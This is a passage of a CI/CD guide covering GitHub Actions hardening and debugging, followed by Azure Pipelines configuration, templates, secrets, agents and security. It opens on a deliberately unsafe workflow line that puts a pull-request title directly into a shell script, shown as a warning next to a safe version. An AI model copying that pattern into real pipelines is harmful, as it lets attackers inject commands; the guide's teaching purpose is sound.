    echo "Title: ${{ github.event.pull_request.title }}"

# SAFE: the value arrives as data in an environment variable
- run: |
    echo "Title: $TITLE"
  env:
    TITLE: ${{ github.event.pull_request.title }}
```

Untrusted fields include PR titles and bodies, branch names, commit messages, issue text, comment text and author emails.

**5. Treat `pull_request_target` and `workflow_run` as privileged.** They run with secrets and a write-capable token. Do not check out and execute PR code in them. `actions/checkout@v7` refuses fork PR code under these triggers unless you set `allow-unsafe-pr-checkout: true`; think hard before doing that.

**6. Use OIDC instead of long-lived cloud keys,** and scope the trust to an environment or branch.

**7. Protect production with environments:** required reviewers, branch restrictions, environment-scoped secrets.

**8. Limit credential persistence.** Add `persist-credentials: false` to `actions/checkout` when the job does not need to push.

**9. Keep actions updated automatically.**

```yaml
# .github/dependabot.yml
version: 2
updates:
  - package-ecosystem: github-actions
    directory: /
    schedule:
      interval: weekly
    groups:
      actions:
        patterns: ['*']
```

**10. Guard the workflow files.** Add `.github/workflows/` to `CODEOWNERS` and require review through branch protection or rulesets.

**11. Restrict what may run.** Use the allowed-actions policy to limit actions to GitHub-authored, verified creators or an explicit list.

**12. Harden caches and artifacts.** Leave `cache-mode` at its trigger-based default for untrusted triggers. Never upload a directory that could contain `.git/config`, `.env` or credentials.

**13. Prove what you built.** Artifact attestations (`permissions: attestations: write` and `id-token: write`) sign build provenance so consumers can verify where a binary came from.

**14. Lint workflows.** `actionlint` catches syntax and expression errors; `zizmor` flags security problems such as injection and unpinned actions.

## 2.11 Debugging

| Technique | How |
| --- | --- |
| Debug logs | Re-run the job and tick **Enable debug logging**, or set the repository variable/secret `ACTIONS_STEP_DEBUG` to `true`. |
| Runner diagnostics | Set `ACTIONS_RUNNER_DEBUG` to `true`. |
| Why was a job skipped? | The log shows the `if` expression and its expanded runtime values. |
| Dump a context | `run: echo '${{ toJSON(github) }}'` (avoid dumping `secrets`). |
| Re-run only what failed | **Re-run failed jobs** on the run page, or `gh run rerun <id> --failed`. |
| Read logs from the terminal | `gh run list`, `gh run view <id> --log-failed`, `gh run watch`. |
| Trigger manually | `gh workflow run ci.yml -f dry-run=true --ref my-branch`. |
| Validate before pushing | `actionlint`, plus the GitHub Actions extension for VS Code (autocomplete, expression validation, hover docs). |
| Run locally | `act` runs many workflows in Docker. It approximates the hosted environment; treat results as a hint. |
| Summaries | Write Markdown to `$GITHUB_STEP_SUMMARY` for test tables and links. |

Common failures:

| Symptom | Likely cause |
| --- | --- |
| Workflow does not start | File not on the triggering branch, YAML error, filter mismatch, or event created by `GITHUB_TOKEN`. |
| `workflow_dispatch` button missing | The workflow file must exist on the default branch. |
| `Resource not accessible by integration` | Missing `permissions` scope. |
| Secret is empty | PR from a fork, wrong environment, or secret name typo. |
| Job skipped unexpectedly | A job in `needs` failed or was skipped; add a status function to `if`. |
| `if` always true | Text outside `${{ }}` in the condition. |
| Cache never hits | Key includes something that changes every run, or the cache was saved on another branch. |
| Scheduled run did not fire | Not on the default branch, repository inactive, or delayed by load. |

---

# Part 3. Azure Pipelines

## 3.1 Anatomy of a pipeline

Azure Pipelines adds one level above jobs: the **stage**. A stage groups jobs into a phase such as Build, Test or Deploy to production, and is where approvals attach.

```mermaid
flowchart TD
    P[Pipeline: azure-pipelines.yml] --> T[trigger / pr / schedules]
    P --> S1[Stage: Build]
    P --> S2[Stage: Deploy staging]
    P --> S3[Stage: Deploy production]
    S1 --> J1[Job<br/>own agent]
    J1 --> ST1[Step: task]
    J1 --> ST2[Step: script]
    S2 --> J2[Deployment job<br/>targets an environment]
    S3 --> J3[Deployment job<br/>approval check]
    S1 -. dependsOn .-> S2
    S2 -. dependsOn .-> S3
```

Unlike GitHub, the YAML file is not discovered automatically. Commit the file, then create the pipeline once: **Pipelines → New pipeline → pick the repository → Existing Azure Pipelines YAML file**. One repository can hold many pipelines, each pointing at a different YAML file.

A first complete pipeline:

```yaml
# azure-pipelines.yml
name: $(Date:yyyyMMdd)$(Rev:.r)          # run number format

trigger:
  branches:
    include: [main]

pr:
  branches:
    include: [main]

pool:
  vmImage: ubuntu-latest

variables:
  nodeVersion: '24.x'

steps:
  - task: UseNode@1
    displayName: Set up Node.js
    inputs:
      version: $(nodeVersion)

  - script: npm ci
    displayName: Install dependencies

  - script: npm run lint
    displayName: Lint

  - script: npm test
    displayName: Test
```

This short form has no `stages` or `jobs`. Azure wraps the steps in one implicit job inside one implicit stage. Add the levels as the pipeline grows:

```yaml
stages:
  - stage: Build
    jobs:
      - job: BuildApp
        pool:
          vmImage: ubuntu-latest
        steps:
          - script: npm ci && npm run build
```

### Top-level keys

| Key | Purpose |
| --- | --- |
| `name` | Run number format. |
| `appendCommitMessageToRunName` | Whether the commit message is appended to the run name. |
| `trigger` | CI trigger (push). |
| `pr` | Pull request trigger (GitHub and Bitbucket repositories). |
| `schedules` | Cron triggers. |
| `parameters` | Typed runtime parameters, shown in the Run dialog. |
| `variables` | Variables, variable groups, variable templates. |
| `resources` | Other repositories, containers, pipelines, packages, webhooks. |
| `pool` | Default agent pool. |
| `lockBehavior` | How runs queue on an exclusive lock: `runLatest` or `sequential`. |
| `stages` / `jobs` / `steps` | The work, at whichever level you start. |
| `extends` | Build this pipeline from a template. |

## 3.2 Triggers

### CI trigger

```yaml
trigger:
  batch: true                    # while a run is active, collect new pushes into one run
  branches:
    include:
      - main
      - release/*
    exclude:
      - release/old-*
  paths:
    include:
      - src/*
    exclude:
      - docs/*
  tags:
    include:
      - v*
```

- If you omit `trigger`, every push to every branch starts a run.
- `trigger: none` disables CI triggers.
- The YAML on the pushed branch decides whether that push triggers.
- A commit message containing `[skip ci]` skips the CI run.

### Pull request trigger

```yaml
pr:
  autoCancel: true               # cancel runs for superseded commits
  drafts: false                  # ignore draft PRs
  branches:
    include: [main]
  paths:
    exclude: [docs/*]
```

Important: `pr:` works for GitHub and Bitbucket Cloud repositories. For **Azure Repos Git**, the `pr:` block is ignored. Configure PR validation as a **branch policy**: Repos → Branches → the branch's policies → Build validation.

For GitHub repositories you can require a team member's comment before building PRs, and set that requirement separately for fork PRs.

### Scheduled trigger

```yaml
schedules:
  - cron: '0 3 * * 1-5'          # 03:00 UTC, Monday to Friday
    displayName: Nightly build
    branches:
      include: [main]
    always: false                # skip if nothing changed since the last scheduled run
    batch: false
```

Cron times are UTC. Schedules defined in the pipeline's UI settings override YAML schedules, so keep them in YAML only.

### Pipeline completion and other resource triggers

```yaml
resources:
  pipelines:
    - pipeline: ci                 # local alias
      source: my-app-ci            # name of the upstream pipeline
      trigger:
        branches:
          include: [main]
        stages: [Build]            # fire when these stages complete

  repositories:
    - repository: shared
      type: git
      name: Platform/shared-config
      trigger:
        branches:
          include: [main]
```

The run can read upstream details through `$(resources.pipeline.ci.runID)` and download its artifacts with `- download: ci`.

### Manual runs

Any pipeline can be started with **Run pipeline**, choosing a branch and filling in `parameters`. From the CLI:

```bash
az pipelines run --name my-app-ci --branch main --parameters environment=staging
```

## 3.3 Stages, jobs and deployment jobs

### Stages

```yaml
stages:
  - stage: Build
    displayName: Build and test
    jobs: [ ... ]

  - stage: DeployStaging
    dependsOn: Build
    condition: and(succeeded(), eq(variables['Build.SourceBranch'], 'refs/heads/main'))
    jobs: [ ... ]

  - stage: DeployProduction
    dependsOn: DeployStaging
    isSkippable: false             # cannot be skipped when someone runs stages out of order
    jobs: [ ... ]
```

- Stages run in the order written. Each depends on the previous one unless you set `dependsOn`.
- `dependsOn: []` removes the dependency so the stage starts immediately, in parallel.
- `trigger: manual` on a stage makes it wait until someone starts it.
- People with the **Manage stage run order** permission can run a later stage before earlier ones finish (for a hotfix, for example). The stage's `condition` is still evaluated, and stages marked `isSkippable: false` cannot be jumped over.

### Jobs

```yaml
jobs:
  - job: Test
    displayName: Unit tests
    pool:
      vmImage: ubuntu-latest
    timeoutInMinutes: 30           # default is 60
    cancelTimeoutInMinutes: 2
    continueOnError: false
    dependsOn: []
    condition: succeeded()
    variables:
      CI: 'true'
    steps: [ ... ]
```

Jobs in a stage run in parallel unless `dependsOn` orders them, and only as many run at once as you have parallel jobs.

### Matrix and parallel strategies

```yaml
jobs:
  - job: Test
    strategy:
      maxParallel: 3
      matrix:
        linux_node22:
          imageName: ubuntu-latest
          nodeVersion: '22.x'
        linux_node24:
          imageName: ubuntu-latest
          nodeVersion: '24.x'
        windows_node24:
          imageName: windows-latest
          nodeVersion: '24.x'
    pool:
      vmImage: $(imageName)
    steps:
      - task: UseNode@1
        inputs:
          version: $(nodeVersion)
      - script: npm ci && npm test
```

Each matrix entry is named and lists its own variables; Azure does not compute a cross product for you. `strategy: parallel: 4` instead runs the same job four times so a test runner can slice the suite.

### Agentless jobs and manual validation

```yaml
  - job: WaitForApproval
    pool: server                   # runs on the server, no agent
    timeoutInMinutes: 1440
    steps:
      - task: ManualValidation@1
        inputs:
          notifyUsers: 'release-managers@example.com'
          instructions: 'Check staging, then resume.'
          onTimeout: reject
```

Other agentless tasks include `Delay@1` and `InvokeRESTAPI@1`. For production gates, prefer an approval check on the environment (see 3.7): it lives outside the YAML, so a pipeline author cannot remove it.

### Deployment jobs

A deployment job targets an **environment**. It records deployment history, applies the environment's checks, and offers rollout strategies.

```yaml
jobs:
  - deployment: DeployWeb
    displayName: Deploy web app
    environment: production
    pool:
      vmImage: ubuntu-latest
    strategy:
      runOnce:
        deploy:
          steps:
            - task: AzureWebApp@1
              inputs:
                azureSubscription: sc-production
                appType: webAppLinux
                appName: my-app-prod
                package: $(Pipeline.Workspace)/app/app.zip
```

Differences from a normal job:

- Source code is **not** checked out. Add `- checkout: self` if you need it.
- Artifacts from the current run are downloaded automatically to `$(Pipeline.Workspace)/<artifact name>`.

Strategies and lifecycle hooks:

| Strategy | Behavior |
| --- | --- |
| `runOnce` | Run every hook once. |
| `rolling` | Update a set of virtual machines in batches (`maxParallel`). |
| `canary` | Roll out in increments (`increments: [10, 25]`), typically on Kubernetes. |

Hooks, in order: `preDeploy`, `deploy`, `routeTraffic`, `postRouteTraffic`, then `on: success` or `on: failure`.

```yaml
strategy:
  canary:
    increments: [10, 50]
    deploy:
      steps:
        - script: ./deploy.sh --weight $(strategy.increment)
    postRouteTraffic:
      steps:
        - script: ./smoke-test.sh
    on:
      failure:
        steps:
          - script: ./rollback.sh
```

### Conditions

```yaml
condition: succeeded()                       # default
condition: succeededOrFailed()               # run unless canceled
condition: always()                          # run even when canceled
condition: failed()
condition: and(succeeded(), eq(variables['Build.Reason'], 'PullRequest'))
condition: and(succeeded(), ne(variables['Build.SourceBranch'], 'refs/heads/main'))
condition: in(dependencies.Build.result, 'Succeeded', 'SucceededWithIssues')
```

A custom condition **replaces** the default `succeeded()`. A condition such as `eq(variables['Build.SourceBranchName'], 'main')` does not look at the run state at all, so the stage keeps running after a failure and may not be cancelable. Wrap custom conditions in `and(succeeded(), ...)`.

## 3.4 Steps and tasks

### Step types

| Shortcut | Runs |
| --- | --- |
| `script:` | `cmd.exe` on Windows, Bash elsewhere |
| `bash:` | Bash on every platform |
| `pwsh:` | PowerShell 7+ on every platform |
| `powershell:` | Windows PowerShell |
| `task:` | A built-in or extension task, `Name@majorVersion` |
| `checkout:` | Fetch a repository (`self`, a repository alias, or `none`) |
| `publish:` | Publish a pipeline artifact |
| `download:` | Download a pipeline artifact |
| `template:` | Insert steps from a template file |

```yaml
steps:
  - checkout: self
    fetchDepth: 0                  # full history; new pipelines default to a shallow fetch
    persistCredentials: true       # keep the token for later git commands
    submodules: recursive
    lfs: true
    clean: true

  - bash: |
      set -euo pipefail
      npm ci
      npm run build
    displayName: Build
    name: build                    # reference name, used for output variables
    workingDirectory: web
    env:
      NODE_ENV: production
    condition: succeeded()
    continueOnError: false
    timeoutInMinutes: 10
    retryCountOnTaskFailure: 2
    failOnStderr: false
```

Common step properties: `displayName`, `name`, `condition`, `continueOnError`, `enabled`, `env`, `timeoutInMinutes`, `retryCountOnTaskFailure`, `target`.

### Tasks

Tasks are versioned as `Name@major`. Azure applies minor updates automatically; you choose when to move to a new major.

| Purpose | Task |
| --- | --- |
| Install tools | `UseNode@1`, `UseDotNet@2`, `UsePythonVersion@0`, `JavaToolInstaller@0` |
| Build .NET | `DotNetCoreCLI@2` |
| Archive and copy | `ArchiveFiles@2`, `CopyFiles@2` |
| Artifacts | `PublishPipelineArtifact@1`, `DownloadPipelineArtifact@2` |
| Cache | `Cache@2` |
| Tests | `PublishTestResults@2`, `PublishCodeCoverageResults@2` |
| Containers | `Docker@2`, `KubernetesManifest@1`, `HelmDeploy@1` |
| Azure | `AzureCLI@2`, `AzureWebApp@1`, `AzureFunctionApp@2`, `AzureKeyVault@2`, `AzureResourceManagerTemplateDeployment@3` |
| Package feeds | `NuGetAuthenticate@1`, `npmAuthenticate@0`, `PipAuthenticate@1` |
| Gates | `ManualValidation@1`, `Delay@1` |
| Secure files | `DownloadSecureFile@1` |

More tasks come from Visual Studio Marketplace extensions, installed at organization level. The YAML editor's task assistant generates the inputs for any installed task.

### Logging commands

Scripts talk to the agent by printing `##vso[...]` lines.

```bash
echo "##vso[task.setvariable variable=appVersion]1.4.2"                  # variable for later steps
echo "##vso[task.setvariable variable=tag;isOutput=true]v1.4.2"          # output variable
echo "##vso[task.setvariable variable=token;issecret=true]$TOKEN"        # masked secret
echo "##vso[build.updatebuildnumber]1.4.2-$(Build.BuildId)"              # rename the run
echo "##vso[build.addbuildtag]release"                                   # tag the run
echo "##vso[task.logissue type=warning]Deprecated flag"                  # warning annotation
echo "##vso[task.logissue type=error]Build failed"
echo "##vso[task.uploadsummary]$(System.DefaultWorkingDirectory)/summary.md"   # Markdown on the run page
echo "##vso[task.complete result=SucceededWithIssues;]Done with warnings"
echo "##[group]Install logs"; npm ci; echo "##[endgroup]"                # collapsible section
```

## 3.5 Variables, parameters and expressions

### The three syntaxes

This is the part of Azure Pipelines that confuses people most. The same value can be read three ways, evaluated at three different times.

| Syntax | Name | Evaluated | Use for | If the value is missing |
| --- | --- | --- | --- | --- |
| `${{ variables.x }}` / `${{ parameters.x }}` | Template expression | When the YAML is compiled, before the run starts | Parameters, structural logic (`if`, `each`) | Becomes an empty string |
| `$(x)` | Macro | At run time, just before each task | Task inputs and scripts | Stays as the literal text `$(x)` |
| `$[variables.x]` | Runtime expression | At run time | Conditions and variable definitions | Becomes an empty string |

A runtime expression must be the entire right-hand side of a definition: `myVar: $[ ... ]`.

```yaml
variables:
  buildConfiguration: Release
  isMain: $[eq(variables['Build.SourceBranch'], 'refs/heads/main')]

steps:
  - script: echo "$(buildConfiguration)"                    # macro
  - ${{ if eq(variables['Build.Reason'], 'PullRequest') }}:  # template expression
      - script: echo "PR build"
  - script: echo "on main"
    condition: eq(variables.isMain, 'true')                 # runtime
```

Variables created during the run (with `task.setvariable`) do not exist at compile time, so `${{ }}` cannot see them.

### Defining variables

```yaml
variables:
  - name: region
    value: westeurope
  - name: imageTag
    value: $(Build.BuildId)
    readonly: true
  - group: shared-settings               # variable group from Pipelines → Library
  - template: variables/common.yml       # variable template
```

Variables can be set at root, stage or job level; the most specific wins. Variables defined in the pipeline's UI settings are also available, and can be marked as overridable at queue time.

Variables become environment variables for scripts: names are upper-cased and dots become underscores, so `Build.BuildId` is `BUILD_BUILDID`. **Secret variables are the exception**: map them explicitly.

```yaml
- script: ./deploy.sh
  env:
    API_KEY: $(apiKey)                   # secret from a variable group
    SYSTEM_ACCESSTOKEN: $(System.AccessToken)
```

### Predefined variables

| Variable | Value |
| --- | --- |
| `Build.SourceBranch` | `refs/heads/main` |
| `Build.SourceBranchName` | `main` |
| `Build.SourceVersion` | Commit SHA |
| `Build.BuildId` | Unique numeric run id |
| `Build.BuildNumber` | Run name from `name:` |
| `Build.Reason` | `IndividualCI`, `PullRequest`, `Schedule`, `Manual`, `ResourceTrigger`... |
| `Build.Repository.Name` | Repository name |
| `Build.SourcesDirectory` | Where code is checked out |
| `Build.ArtifactStagingDirectory` | Scratch folder for files you will publish |
| `Pipeline.Workspace` | Root folder for the run; artifacts download here |
| `System.DefaultWorkingDirectory` | Default working directory |
| `Agent.OS`, `Agent.TempDirectory` | Agent details |
| `System.PullRequest.PullRequestId`, `System.PullRequest.TargetBranch` | PR details |
| `System.AccessToken` | Job access token for Azure DevOps APIs |
| `Environment.Name`, `Strategy.Name` | Available in deployment jobs |

### Output variables

```yaml
stages:
  - stage: Build
    jobs:
      - job: Version
        steps:
          - bash: echo "##vso[task.setvariable variable=tag;isOutput=true]1.4.$(Build.BuildId)"
            name: setTag

      - job: Package                       # same stage, another job
        dependsOn: Version
        variables:
          tag: $[ dependencies.Version.outputs['setTag.tag'] ]
        steps:
          - script: echo "$(tag)"

  - stage: Deploy                          # another stage
    dependsOn: Build
    variables:
      tag: $[ stageDependencies.Build.Version.outputs['setTag.tag'] ]
    jobs:
      - job: Go
        steps:
          - script: echo "$(tag)"
```

| From | Syntax |
| --- | --- |
| Later step, same job | `$(setTag.tag)` |
| Another job, same stage | `dependencies.<job>.outputs['<step>.<var>']` |
| A job in another stage | `stageDependencies.<stage>.<job>.outputs['<step>.<var>']` |
| A stage-level `condition` | `dependencies.<stage>.outputs['<job>.<step>.<var>']` |
| Output of a deployment job | `dependencies.<job>.outputs['<job>.<step>.<var>']` (the job name repeats for `runOnce`) |

The consuming job or stage must list the producer in `dependsOn`.

### Runtime parameters

Parameters are typed, validated, and shown in the Run dialog. They are resolved at compile time, so they can shape the pipeline's structure.

```yaml
parameters:
  - name: environment
    displayName: Target environment
    type: string
    default: staging
    values: [staging, production]
  - name: runLoadTests
    type: boolean
    default: false
  - name: regions
    type: object
    default: [westeurope, northeurope]

stages:
  - ${{ each region in parameters.regions }}:
      - stage: Deploy_${{ region }}
        jobs:
          - job: Deploy
            steps:
              - script: ./deploy.sh ${{ parameters.environment }} ${{ region }}

  - ${{ if eq(parameters.runLoadTests, true) }}:
      - stage: LoadTest
        jobs:
          - job: Run
            steps:
              - script: ./load-test.sh
```

Types: `string`, `stringList`, `number`, `boolean`, `object`, `step`, `stepList`, `job`, `jobList`, `deployment`, `deploymentList`, `stage`, `stageList`.

Parameters versus variables: parameters are typed, fixed for the run and cannot hold secrets; variables are strings and can change during the run.

### Expression functions

| Group | Functions |
| --- | --- |
| Comparison | `eq`, `ne`, `gt`, `ge`, `lt`, `le`, `in`, `notIn` |
| Logic | `and`, `or`, `not`, `xor`, `iif` |
| Strings | `contains`, `startsWith`, `endsWith`, `format`, `join`, `replace`, `split`, `lower`, `upper`, `trim`, `length` |
| Collections | `containsValue`, `coalesce`, `convertToJson` |
| Status | `succeeded`, `succeededOrFailed`, `failed`, `canceled`, `always` |
| Counter | `counter(prefix, seed)` increments each run per prefix |

```yaml
variables:
  major: 1
  minor: 4
  patch: $[counter(format('{0}.{1}', variables['major'], variables['minor']), 0)]
name: $(major).$(minor).$(patch)
```

## 3.6 Templates, extends and resources

Templates are Azure's reuse mechanism. A template is a YAML file holding steps, jobs, stages or variables, with typed parameters.

### Include templates

```yaml
# templates/steps/node-build.yml
parameters:
  - name: nodeVersion
    type: string
    default: '24.x'
  - name: runTests
    type: boolean
    default: true

steps:
  - task: UseNode@1
    inputs:
      version: ${{ parameters.nodeVersion }}
  - script: npm ci
  - ${{ if parameters.runTests }}:
      - script: npm test
  - script: npm run build
```

```yaml
# azure-pipelines.yml
jobs:
  - job: Build
    steps:
      - template: templates/steps/node-build.yml
        parameters:
          nodeVersion: '22.x'
```

The same pattern works one level up: `- template: jobs/deploy.yml` under `jobs:`, `- template: stages/release.yml` under `stages:`, and `- template: vars/common.yml` under `variables:`.

### Templates from another repository

```yaml
resources:
  repositories:
    - repository: templates              # alias
      type: git                          # Azure Repos; use 'github' with an endpoint for GitHub
      name: Platform/pipeline-templates
      ref: refs/tags/v2.1.0              # pin to a tag

jobs:
  - template: jobs/build.yml@templates
```

### Extends templates

With `extends`, the template owns the skeleton and the pipeline only fills in permitted slots. A central team can guarantee that security steps always run.

```yaml
# pipeline-templates/secure-pipeline.yml
parameters:
  - name: buildSteps
    type: stepList
    default: []

stages:
  - stage: Build
    jobs:
      - job: Build
        steps:
          - script: ./scan-for-secrets.sh           # always runs first
          - ${{ each step in parameters.buildSteps }}:
              - ${{ if in(step.task, 'Bash@3', 'CmdLine@2', 'PowerShell@2') }}:
                  - script: echo "Inline script steps are not allowed" && exit 1
              - ${{ else }}:
                  - ${{ step }}
```

```yaml
# azure-pipelines.yml in an application repository
resources:
  repositories:
    - repository: templates
      type: git
      name: Platform/pipeline-templates
      ref: refs/tags/v2.1.0

extends:
  template: secure-pipeline.yml@templates
  parameters:
    buildSteps:
      - task: UseNode@1
        inputs:
          version: '24.x'
      - task: Npm@1
        inputs:
          command: ci
```

Pair this with the **Required template** check on environments and service connections, so only pipelines that extend the approved template can deploy.

### Resources

| Resource | Purpose |
| --- | --- |
| `repositories` | Extra repositories to check out or load templates from. |
| `containers` | Container images for container jobs and services. |
| `pipelines` | Upstream pipelines whose artifacts you consume or whose completion triggers you. |
| `packages` | NuGet or npm packages from GitHub Packages. |
| `webhooks` | External events that trigger the pipeline. |

Checking out several repositories:

```yaml
resources:
  repositories:
    - repository: tools
      type: git
      name: Platform/build-tools

steps:
  - checkout: self                 # lands in $(Build.SourcesDirectory)/<repo name>
  - checkout: tools
```

## 3.7 Service connections, environments, approvals and secrets

### Service connections

A service connection stores how the pipeline authenticates to an external system: Azure, a container registry, Kubernetes, GitHub, and others. Create them in **Project settings → Service connections** and reference them by name.

```yaml
- task: AzureCLI@2
  displayName: List web apps
  inputs:
    azureSubscription: sc-production          # service connection name
    scriptType: bash
    scriptLocation: inlineScript
    inlineScript: az webapp list --output table
```

- For Azure, choose **workload identity federation**. Azure DevOps and Microsoft Entra exchange short-lived tokens, so no secret is stored or rotated. This is the Azure Pipelines equivalent of GitHub OIDC.
- Each pipeline must be authorized to use a connection. Avoid "grant access to all pipelines" for production connections.
- Approvals and checks can be attached to a service connection as well as to an environment.
- Create one connection per environment, scoped to the smallest resource group that works.
- A newer **Azure DevOps** service connection type (preview) lets pipelines call Azure DevOps itself with an Entra identity instead of a PAT, for example to check out a repository from another organization or to run `az devops` commands with `AzureCLI@3` and `connectionType: azureDevOps`.

### Environments

Create environments in **Pipelines → Environments**. An environment can be empty (a logical target) or hold Kubernetes namespaces or virtual machines.

```yaml
environment: production                      # by name
environment:
  name: production
  resourceType: virtualMachine
  tags: web                                  # deploy to VMs with this tag
environment: production.my-namespace         # a Kubernetes resource in the environment
```

### Approvals and checks

Checks are configured on the resource in the UI, not in YAML. That separation is deliberate: the owner of production controls the gate, not the author of the pipeline.

| Check | Effect |
| --- | --- |
| Approvals | Named users or groups must approve before the stage runs. |
| Branch control | Only runs from allowed branches may use the resource. |
| Business hours | Deployments start only inside a time window. |
| Exclusive lock | One run at a time uses the resource (`lockBehavior` decides the queueing). |
| Required template | The pipeline must extend a specific template. |
| Evaluate artifact | Container images must pass a policy. |
| Invoke Azure Function / REST API | Call out to a custom gate. |
| Query Azure Monitor alerts | Block while alerts are active. |

Checks run once per stage, before any job in the stage that uses the resource starts.

### Secrets

| Where | Use |
| --- | --- |
| Secret variable in pipeline settings | A secret used by one pipeline. |
| Variable group (Library) | Secrets shared by several pipelines. |
| Variable group linked to Azure Key Vault | The best default: secrets stay in Key Vault and are fetched per run. |
| `AzureKeyVault@2` task | Fetch secrets in the middle of a job. |
| Secure files (Library) | Certificates, keystores, provisioning profiles. |

```yaml
variables:
  - group: prod-secrets                      # Key Vault-linked variable group

steps:
  - task: AzureKeyVault@2
    inputs:
      azureSubscription: sc-production
      KeyVaultName: kv-myapp-prod
      SecretsFilter: 'DbPassword,ApiKey'

  - script: ./migrate.sh
    env:
      DB_PASSWORD: $(DbPassword)             # secrets must be mapped explicitly

  - task: DownloadSecureFile@1
    name: cert
    inputs:
      secureFile: signing.pfx
  - script: ./sign.sh "$(cert.secureFilePath)"
```

Secrets are masked in logs, are not passed to scripts unless mapped through `env`, and are not available to builds of fork pull requests unless you explicitly allow it (do not).

## 3.8 Agents, pools and containers

### Microsoft-hosted agents

```yaml
pool:
  vmImage: ubuntu-latest
```

| OS | `vmImage` labels |
| --- | --- |
| Linux | `ubuntu-latest`, `ubuntu-24.04`, `ubuntu-22.04` |
| Windows | `windows-latest` / `windows-2025-vs2026` (Windows Server 2025, Visual Studio 2026), `windows-2025` (Visual Studio 2022), `windows-2022` |
| macOS | `macOS-latest`, `macOS-15` |

- Linux and Windows agents are 2-core VMs with 7 GB of RAM and 14 GB of SSD storage.
- Each job gets a fresh VM.
- The free grant is one parallel job with 1,800 minutes per month and a 60-minute limit per job. Paid parallel jobs run up to 360 minutes per job with no monthly cap.
- New public projects can no longer be created; existing ones keep their free grant until they convert to private in 2027.
- As on GitHub, `-latest` labels move. The switch of `windows-latest` to the Visual Studio 2026 image is rolling out now, so pin a label if a toolchain change would break you.

### GitHub-hosted agents in Azure Pipelines

A second hosted pool runs on the same infrastructure as GitHub Actions. It offers larger machines and Apple silicon.

```yaml
pool:
  name: 'GitHub-hosted Agents'
  vmImage: 'ubuntu-24.04-8-core'
```

This pool is billed per minute by machine size, with no free minutes, and its jobs do not consume parallel jobs. The macOS sizes are generally available; Linux and Windows sizes are in public preview. Existing pipelines stay on their current pool unless you change them.

### Self-hosted agents

```yaml
pool:
  name: Linux-Build-Pool
  demands:
    - docker
    - Agent.OS -equals Linux
```

- Register agents into a pool in **Organization or Project settings → Agent pools**.
- `demands` match agent capabilities (installed tools, OS, custom values).
- **Managed DevOps Pools** give you Azure-hosted agents that scale on demand in your own subscription and virtual network, with your choice of VM size and image. Microsoft is adding new capabilities there in preference to the older virtual machine scale set pools.
- Long-lived self-hosted agents keep state between jobs. Use `workspace: clean: all` or ephemeral agents for anything sensitive.

### Container jobs and services

```yaml
resources:
  containers:
    - container: node
      image: node:24-bookworm
    - container: pg
      image: postgres:17
      env:
        POSTGRES_PASSWORD: postgres
      ports:
        - 5432:5432

jobs:
  - job: IntegrationTests
    pool:
      vmImage: ubuntu-latest
    container: node                    # steps run inside this container
    services:
      postgres: pg                     # reachable by the name "postgres"
    steps:
      - script: npm ci && npm run test:integration
        env:
          DATABASE_URL: postgres://postgres:postgres@postgres:5432/postgres
```

Private registries need a Docker Registry service connection (`endpoint:` on the container resource). A single step can run elsewhere with `target: host` or `target: <container alias>`.

## 3.9 Artifacts, caching and test results

### Pipeline artifacts

```yaml
# Producer
- publish: $(Build.ArtifactStagingDirectory)/app.zip
  artifact: app

# Consumer in a later job or stage
- download: current
  artifact: app
# files are now in $(Pipeline.Workspace)/app/
```

`publish` and `download` are shortcuts for `PublishPipelineArtifact@1` and `DownloadPipelineArtifact@2`. Use `download: <pipeline alias>` to pull artifacts from another pipeline declared under `resources.pipelines`. `PublishBuildArtifacts@1` is the older mechanism; use pipeline artifacts in new work.

For versioned packages that other teams consume, publish to **Azure Artifacts** feeds (NuGet, npm, Maven, Python, Universal Packages) instead of pipeline artifacts.

### Caching

```yaml
variables:
  npm_config_cache: $(Pipeline.Workspace)/.npm

steps:
  - task: Cache@2
    displayName: Cache npm
    inputs:
      key: 'npm | "$(Agent.OS)" | package-lock.json'
      restoreKeys: |
        npm | "$(Agent.OS)"
      path: $(npm_config_cache)
      cacheHitVar: NPM_CACHE_RESTORED

  - script: npm ci
```

Key segments are separated by `|`. A quoted segment is a literal string; an unquoted path is hashed by file content. Caches are scoped to the pipeline and branch, with read access to the target branch for PRs.

### Test results and coverage

```yaml
- script: npm test -- --reporters=default --reporters=jest-junit
  displayName: Run tests

- task: PublishTestResults@2
  condition: succeededOrFailed()         # publish even when tests fail
  inputs:
    testResultsFormat: JUnit
    testResultsFiles: '**/junit.xml'
    failTaskOnFailedTests: true

- task: PublishCodeCoverageResults@2
  inputs:
    summaryFileLocation: '$(System.DefaultWorkingDirectory)/coverage/cobertura-coverage.xml'
```

Results appear on the run's **Tests** and **Code Coverage** tabs. GitHub Actions has no built-in equivalent; there you write to the step summary or use a reporting action.

## 3.10 Security hardening

**1. Protect the YAML.** The pipeline definition is code. Require pull requests and reviewers on the branches that deploy.

**2. Put gates on resources, not in YAML.** Approvals, branch control and required-template checks on environments and service connections cannot be edited away by a pipeline author.

**3. Use workload identity federation** for every Azure service connection. Retire connections that hold secrets.

**4. Scope service connections narrowly.** One per environment, least-privilege role, authorized per pipeline.

**5. Standardize with `extends` templates** and enforce them with the Required template check.

**6. Tighten the job access token.** In organization and project settings, enable "Limit job authorization scope to current project" and "Protect access to repositories in YAML pipelines", so `System.AccessToken` reaches only the repositories the YAML references.

**7. Keep secrets in Key Vault,** linked through variable groups. Map them through `env`; never echo them or pass them as arguments.

**8. Restrict what scripts can change.**

```yaml
steps:
  - script: ./third-party-tool.sh
    target:
      settableVariables: none            # this step cannot set pipeline variables
```

Also enable "Limit variables that can be set at queue time", and mark fixed values `readonly: true`.

**9. Treat fork pull requests as hostile.** For GitHub repositories, do not make secrets available to fork builds, and require a team member's comment before a fork PR builds.

**10. Do not interpolate untrusted values into scripts.** `$(Build.SourceBranchName)` and PR titles are attacker-controlled text. Pass them through `env` and quote them in the script.

**11. Harden self-hosted agents.** Run them as a low-privilege account, isolate pools by trust level, and never use a production-connected pool for PR validation.

**12. Retire classic pipelines.** YAML pipelines get the security features (resource checks, scoped tokens). Disable creation of classic build and release pipelines in organization settings.

## 3.11 Debugging

| Technique | How |
| --- | --- |
| Verbose logs | Tick **Enable system diagnostics** when running, or set the variable `System.Debug` to `true`. |
| See the compiled YAML | In the pipeline editor: **Validate**, and **Download full YAML** to see templates expanded. |
| Re-run only what failed | **Rerun failed jobs** on the run page. |
| Retry flaky steps | `retryCountOnTaskFailure: 2` on the step. |
| Run from the terminal | `az pipelines run`, `az pipelines runs list`, `az pipelines runs show --id <id>`. |
